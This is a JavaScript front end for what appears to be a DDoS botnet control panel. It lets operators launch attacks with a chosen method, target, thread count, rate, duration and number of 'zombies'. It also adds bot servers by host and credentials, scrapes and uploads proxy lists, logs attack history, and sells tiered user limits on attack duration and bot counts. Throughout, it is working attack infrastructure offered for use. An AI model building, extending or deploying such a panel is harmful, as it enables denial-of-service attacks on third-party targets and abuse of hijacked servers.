let currentUser = null;

async function login() {
  const u = document.getElementById('login-user').value;
  const p = document.getElementById('login-pass').value;
  const err = document.getElementById('login-err');
  err.classList.add('hidden');

  try {
    const res = await fetch('/api/login', {
      method: 'POST', headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({username: u, password: p})
    });
    const data = await res.json();
    if (res.ok) { currentUser = data.user; initApp(); }
    else { err.innerText = data.error; err.classList.remove('hidden'); }
  } catch (e) { err.innerText = 'Connection error'; err.classList.remove('hidden'); }
}

async function logout() { await fetch('/api/logout'); window.location.reload(); }

function toggleSidebar() {
  const sidebar = document.getElementById('sidebar');
  const overlay = document.getElementById('sidebar-overlay');
  sidebar.classList.toggle('-translate-x-full');
  overlay.classList.toggle('hidden');
}

function nav(page, el) {
  document.querySelectorAll('.content').forEach(c => c.classList.add('hidden'));
  document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
  document.getElementById('page-' + page).classList.remove('hidden');
  if(el) el.classList.add('active');
  
  if (window.innerWidth < 768) toggleSidebar(); // Close sidebar on mobile navigation

  if(page === 'servers') loadServers();
  if(page === 'users') loadUsers();
  if(page === 'history') loadHistory();
  if(page === 'proxies') loadProxies();
}

async function initApp() {
  document.getElementById('login-screen').classList.add('hidden');
  const app = document.getElementById('app');
  app.classList.remove('hidden');
  app.classList.add('flex');
  document.getElementById('top-username').innerText = currentUser.username;
  document.getElementById('top-role').innerText = currentUser.role;
  if (currentUser.role === 'owner' || currentUser.role === 'admin') {
    document.querySelectorAll('.admin-only').forEach(e => e.classList.remove('hidden'));
  }
  document.getElementById('lim-dur').innerText = currentUser.maxDuration === 0 ? 'Unlimited' : currentUser.maxDuration + 's';
  document.getElementById('lim-zombie').innerText = currentUser.maxZombies === 0 ? 'Unlimited' : currentUser.maxZombies;
  loadDashboard();
}

async function loadDashboard() {
  const res = await fetch('/api/stats'); const data = await res.json();
  document.getElementById('s-total').innerText = data.totalZombies;
  document.getElementById('s-online').innerText = data.onlineZombies;
  document.getElementById('s-busy').innerText = data.busyZombies;
  document.getElementById('s-free').innerText = data.freeZombies;
  document.getElementById('zombie-avail').innerText = data.freeZombies + ' free';
  document.getElementById('s-proxies').innerText = data.totalProxies;
  document.getElementById('proxy-updated').innerText = data.lastProxyUpdate ? new Date(data.lastProxyUpdate).toLocaleString() : 'Never';
}

async function startAttack(btn) {
  const resDiv = document.getElementById('atk-result');
  const payload = {
    method: document.getElementById('atk-method').value,
    target: document.getElementById('atk-target').value,
    threads: document.getElementById('atk-threads').value,
    rate: document.getElementById('atk-rate').value,
    duration: document.getElementById('atk-duration').value,
    zombieCount: document.getElementById('atk-zombies').value
  };
  btn.innerText = 'Launching...'; btn.disabled = true;
  resDiv.innerHTML = '<span class="text-indigo-400">Connecting...</span>';
  const res = await fetch('/api/attack', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(payload) });
  const data = await res.json();
  if (res.ok) {
    let html = '<span class="text-emerald-400">' + data.message + '</span>';
    if (data.details.failed.length > 0) html += '<br><span class="text-red-400 text-xs">Failed: ' + data.details.failed.join(', ') + '</span>';
    resDiv.innerHTML = html; loadDashboard();
  } else resDiv.innerHTML = '<span class="text-red-400">' + data.error + '</span>';
  btn.innerText = '🚀 Launch Attack'; btn.disabled = false;
}

async function loadServers() {
  const res = await fetch('/api/servers'); const data = await res.json();
  document.getElementById('servers-table').innerHTML = data.map(s => {
    const st = s.status === 'offline' ? '<span class="text-red-400">Offline</span>' : '<span class="text-emerald-400">Online</span>';
    const us = s.busy ? '<span class="text-amber-400">Attacking</span>' : '<span class="text-slate-400">Free</span>';
    return `<tr class="border-b border-white/5">
      <td class="px-4 py-3 text-sm">${s.name}</td>
      <td class="px-4 py-3 text-sm"><code>${s.host}</code></td>
      <td class="px-4 py-3"><span class="text-xs font-bold uppercase ${s.type === 'rdp' ? 'text-purple-400' : 'text-blue-400'}">${s.type}</span></td>
      <td class="px-4 py-3">${st}</td>
      <td class="px-4 py-3">${us}</td>
      <td class="px-4 py-3"><button onclick="delServer('${s.id}')" class="bg-red-600 text-white px-3 py-1 rounded-lg text-xs">Delete</button></td>
    </tr>`;
  }).join('');
}

async function addServer() {
  const payload = {
    name: document.getElementById('srv-name').value,
    host: document.getElementById('srv-host').value,
    port: document.getElementById('srv-port').value,
    username: document.getElementById('srv-user').value,
    password: document.getElementById('srv-pass').value,
    type: document.getElementById('srv-type').value
  };
  await fetch('/api/servers', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(payload) });
  document.getElementById('modal-server').classList.remove('flex');
  loadServers();
}

async function delServer(id) { if(!confirm('Delete?')) return; await fetch('/api/servers/' + id, { method: 'DELETE' }); loadServers(); }

async function loadUsers() {
  const res = await fetch('/api/users'); const data = await res.json();
  document.getElementById('users-table').innerHTML = data.map(u => `
    <tr class="border-b border-white/5">
      <td class="px-4 py-3 text-sm">${u.username}</td>
      <td class="px-4 py-3 capitalize text-sm">${u.role}</td>
      <td class="px-4 py-3 text-sm">${u.maxDuration === 0 ? '∞' : u.maxDuration + 's'}</td>
      <td class="px-4 py-3 text-sm">${u.maxZombies === 0 ? '∞' : u.maxZombies}</td>
      <td class="px-4 py-3">${u.username !== 'root' ? `<button onclick="delUser('${u.username}')" class="bg-red-600 text-white px-3 py-1 rounded-lg text-xs">Delete</button>` : '<span class="text-slate-500 text-xs">Protected</span>'}</td>
    </tr>
  `).join('');
}

async function addUser() {
  const payload = {
    username: document.getElementById('usr-name').value,
    password: document.getElementById('usr-pass').value,
    role: document.getElementById('usr-role').value,
    maxDuration: document.getElementById('usr-maxdur').value,
    maxZombies: document.getElementById('usr-maxzombie').value
  };
  const res = await fetch('/api/users', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(payload) });
  const data = await res.json();
  if(res.ok) { document.getElementById('modal-user').classList.remove('flex'); loadUsers(); } else alert(data.error);
}

async function delUser(username) { if(!confirm('Delete user?')) return; await fetch('/api/users/' + username, { method: 'DELETE' }); loadUsers(); }

async function loadHistory() {
  const res = await fetch('/api/stats'); const data = await res.json();
  document.getElementById('history-table').innerHTML = data.history.map(h => `
    <tr class="border-b border-white/5">
      <td class="px-4 py-3 text-sm">${h.user}</td>
      <td class="px-4 py-3 text-sm uppercase">${h.method}</td>
      <td class="px-4 py-3 text-sm"><code>${h.target}</code></td>
      <td class="px-4 py-3 text-sm">${h.zombies}</td>
      <td class="px-4 py-3 text-xs text-slate-400">${new Date(h.time).toLocaleString()}</td>
    </tr>
  `).join('') || '<tr><td colspan="5" class="text-center py-4 text-slate-500">No history</td></tr>';
}

async function loadProxies() {
  const res = await fetch('/api/proxies'); const data = await res.json();
  document.getElementById('proxy-count').innerText = data.count;
  document.getElementById('proxy-last-update').innerText = data.lastUpdated ? new Date(data.lastUpdated).toLocaleString() : 'Never';
  document.getElementById('proxy-table').innerHTML = data.list.map(p => `
    <tr class="border-b border-white/5">
      <td class="px-4 py-3 font-mono text-sm">${p}</td>
      <td class="px-4 py-3"><button onclick="delProxy('${encodeURIComponent(p)}')" class="bg-red-600 text-white px-3 py-1 rounded-lg text-xs">Remove</button></td>
    </tr>
  `).join('') || '<tr><td colspan="2" class="text-center py-4 text-slate-500">No proxies</td></tr>';
}

async function scrapeProxies(btn) {
  btn.innerText = 'Scraping...'; btn.disabled = true;
  const res = await fetch('/api/proxies/scrape', { method: 'POST' });
  const data = await res.json();
  if (data.success) { alert('Scraped ' + data.count + ' proxies!'); loadProxies(); }
  else alert('Failed: ' + data.error);
  btn.innerText = '🌐 Scrape Live'; btn.disabled = false;
}

async function uploadProxies(input) {
  if (!input.files[0]) return;
  const formData = new FormData(); formData.append('file', input.files[0]);
  const res = await fetch('/api/proxies/upload', { method: 'POST', body: formData });
  const data = await res.json();
  if (data.success) { alert('Added ' + data.count + ' proxies!'); loadProxies(); }
  else alert('Failed: ' + data.error);
  input.value = '';
}

async function addProxy() {
  const proxy = document.getElementById('proxy-input').value.trim();
  if(!proxy) return;
  const res = await fetch('/api/proxies/add', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({proxy}) });
  const data = await res.json();
  if(res.ok) { document.getElementById('modal-proxy').classList.remove('flex'); document.getElementById('proxy-input').value = ''; loadProxies(); }
  else alert(data.error);
}

async function delProxy(proxy) {
  if(!confirm('Remove?')) return;
  await fetch('/api/proxies/' + proxy, { method: 'DELETE' });
  loadProxies();
}

fetch('/api/me').then(r => { if(r.ok) r.json().then(u => { currentUser = u; initApp(); }); });
setInterval(() => { if (document.getElementById('app') && !document.getElementById('app').classList.contains('hidden')) loadDashboard(); }, 10000);